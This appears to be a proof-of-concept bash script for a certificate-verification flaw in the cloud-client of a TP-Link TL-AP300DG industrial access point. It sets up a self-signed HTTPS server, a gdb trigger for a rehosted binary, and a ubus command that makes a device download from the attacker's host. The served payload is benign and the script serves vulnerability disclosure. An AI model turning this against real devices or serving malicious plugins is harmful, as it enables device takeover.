#!/usr/bin/env bash
# TLAP300DG-F7 - cloud-client HTTPS downloads without certificate verification
# TP-Link TL-AP300DG Industrial V1.0 (1.0.8 Build 20231102 Rel.37389), /bin/cloud-client
#
# Usage: ./poc.sh [port]
#
# The script starts a self-signed HTTPS server serving a benign plugin-like file and prints
# the URL plus the trigger commands. When the device (or a rehosted cloud-client) downloads
# a plugin/template/resource with resource type 0, 2, 0xa or 3, it accepts this certificate
# and fetches the file. Firmware-class downloads (types 1 and 0xb) are verified and are not
# affected.
set -u
PORT="${1:-8443}"
DIR=/tmp/tlap300dg-f7

mkdir -p "$DIR"
echo "TLAP300DG-F7 benign payload" > "$DIR/plugin.bin"
if [ ! -f "$DIR/cert.pem" ]; then
    openssl req -x509 -newkey rsa:2048 -nodes -keyout "$DIR/key.pem" -out "$DIR/cert.pem" \
        -days 2 -subj "/CN=tplink-cloud.invalid" >/dev/null 2>&1
fi

cat > "$DIR/https_server.py" <<'PY'
import http.server, ssl, sys
port = int(sys.argv[1]); root = sys.argv[2]
class H(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        print("[server] GET %s" % self.path, flush=True)
        super().do_GET()
    def do_HEAD(self):
        print("[server] HEAD %s" % self.path, flush=True)
        super().do_HEAD()
srv = http.server.HTTPServer(("0.0.0.0", port), lambda *a, **k: H(*a, directory=root, **k))
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(root + "/cert.pem", root + "/key.pem")
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
print("[server] self-signed HTTPS on port %d" % port, flush=True)
srv.serve_forever()
PY

cat > "$DIR/gdb_trigger.cmd" <<'GDB'
# Laboratory trigger: call the internal download wrapper with resource type 0xa.
# Start the rehosted cloud-client with: qemu-mips-static -g 23495 /bin/cloud-client
set pagination off
set confirm off
set architecture mips
set endian big
target remote :23495
break *0x417608
continue
set {char[64]}0x47c900 = "https://127.0.0.1:8443/plugin.bin"
set $a0 = 0x47c900
set $a1 = 0xa
set $ra = 0
set $pc = 0x409620
continue
detach
quit
GDB

echo "[*] directory: $DIR"
echo "[*] on-device trigger (cloud-bound device):"
echo "    ubus call cloudclient download_file '{\"download_file_url\":\"https://<this-host>:$PORT/plugin.bin\",\"download_end_cb_cmd\":\"true\"}'"
echo "[*] laboratory trigger (rehosted cloud-client):"
echo "    qemu-mips-static -g 23495 /bin/cloud-client   # then: gdb-multiarch -x $DIR/gdb_trigger.cmd"
echo "[*] start the server now; the first HEAD/GET proves the certificate was not verified"
exec python3 "$DIR/https_server.py" "$PORT" "$DIR"
